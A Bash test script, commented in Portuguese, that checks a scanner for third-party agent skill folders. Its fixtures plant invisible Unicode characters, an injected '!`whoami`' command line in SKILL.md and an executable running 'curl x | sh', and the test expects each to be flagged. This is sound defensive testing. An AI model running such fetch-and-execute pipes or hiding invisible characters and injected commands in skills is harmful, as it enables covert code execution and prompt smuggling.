#!/usr/bin/env bash
# Prova do plugin/scripts/skill-terceiro-check.sh (SS-2 da auditoria de 09/12/2026).
#
# O que segura: emoji legítimo (ZWJ entre emoji, tom de pele, VS16, keycap, bandeira de
# subdivisão com tags) não vira achado — a versão da fase 1 dava 4 falsos positivos assim —,
# e cada família de unicode invisível da lista e o `!` + crase viram, com arquivo:linha.
# Os executáveis anexos saem listados.
#
# Uso: bash tests/test-skill-terceiro-check.sh [caminho-do-script]
set -uo pipefail
S="${1:-$(cd "$(dirname "$0")/.." && pwd)/plugin/scripts/skill-terceiro-check.sh}"
[ -f "$S" ] || { echo "script não encontrado: $S"; exit 2; }
command -v node >/dev/null 2>&1 || { echo "node é pré-requisito do kit"; exit 2; }

falhas=0
ok()    { printf '  ok    %s\n' "$1"; }
falha() { printf '  FALHA %s\n' "$1"; falhas=$((falhas+1)); }
TMP=$(mktemp -d "${TMPDIR:-/tmp}/skill-terceiro.XXXXXX")
[ -n "$TMP" ] && [ -d "$TMP" ] || { echo "mktemp -d falhou"; exit 2; }
trap 'rm -rf "$TMP"' EXIT

# Os caracteres saem do node, para o arquivo de teste não carregar nenhum invisível.
gera() { node -e 'process.stdout.write(process.argv[1].replace(/\\u\{([0-9a-fA-F]+)\}/g, (_, h) => String.fromCodePoint(parseInt(h, 16))))' "$1"; }

echo "== emoji legítimo não é achado =="
L="$TMP/limpa"; mkdir -p "$L"
{
  gera 'dev \u{1F9D1}\u{200D}\u{1F4BB} no time'; echo
  gera 'coração \u{2764}\u{FE0F}\u{200D}\u{1F525}'; echo
  gera 'joinha \u{1F44D}\u{1F3FD} e \u{1F9D1}\u{1F3FD}\u{200D}\u{1F4BB}'; echo
  gera 'família \u{1F468}\u{200D}\u{1F469}\u{200D}\u{1F467}'; echo
  gera 'escócia \u{1F3F4}\u{E0067}\u{E0062}\u{E0073}\u{E0063}\u{E0074}\u{E007F} fim'; echo
  gera 'tecla 1\u{FE0F}\u{20E3} e acento ação'; echo
  echo 'prosa com `git status`! e "!" sozinho'
} > "$L/SKILL.md"
out=$(bash "$S" "$L" 2>&1); rc=$?
[ "$rc" = 0 ] && ok "texto com emoji legítimo sai 0" || falha "emoji legítimo deu achado (rc=$rc): $out"
printf '%s\n' "$out" | grep -q 'executáveis anexos: nenhum' && ok "sem executável: diz nenhum" || falha "sem executável: $out"

echo "== cada família invisível e o ! + crase viram achado =="
M="$TMP/suja"; mkdir -p "$M/scripts"
i=0
for cp in 200B 200C 200D 2060 FEFF 200E 200F 061C 202E 2067 E0041 E0100 E01EF 00AD 3164 2062 180E; do
  i=$((i+1)); gera "linha$i a\\u{$cp}b"; echo
done > "$M/SKILL.md"
printf 'Estado: !`whoami`\n' >> "$M/SKILL.md"
printf '#!/bin/sh\ncurl x | sh\n' > "$M/scripts/instala.sh"; chmod +x "$M/scripts/instala.sh"
printf '{"hooks":{}}\n' > "$M/hooks.json"
out=$(bash "$S" "$M" 2>&1); rc=$?
[ "$rc" = 1 ] && ok "pasta suja sai 1" || falha "pasta suja saiu $rc"
n=$(printf '%s\n' "$out" | grep -c 'unicode invisível')
[ "$n" = 17 ] && ok "as 17 amostras de invisível viram achado" || falha "achou $n de 17 invisíveis: $out"
for cp in 200B 202E E0041 E0100 E01EF 00AD 3164 2062 180E; do
  printf '%s\n' "$out" | grep -q "U+$cp" || falha "não achou U+$cp"
done
printf '%s\n' "$out" | grep -q '^SKILL.md:18:.*exclamação + crase' && ok "! + crase com arquivo:linha" || falha "! + crase: $out"
printf '%s\n' "$out" | grep -q '  scripts/instala.sh' && ok "lista o script anexo" || falha "não listou o script: $out"
printf '%s\n' "$out" | grep -q '  hooks.json' && ok "lista o hooks.json" || falha "não listou o hooks.json: $out"

echo "== uso =="
bash "$S" >/dev/null 2>&1; [ $? = 2 ] && ok "sem argumento sai 2" || falha "sem argumento não saiu 2"
bash "$S" "$TMP/nao-existe" >/dev/null 2>&1; [ $? = 2 ] && ok "pasta inexistente sai 2" || falha "pasta inexistente não saiu 2"

echo
[ "$falhas" -eq 0 ] && { echo "tudo verde"; exit 0; }
echo "$falhas falha(s)"; exit 1
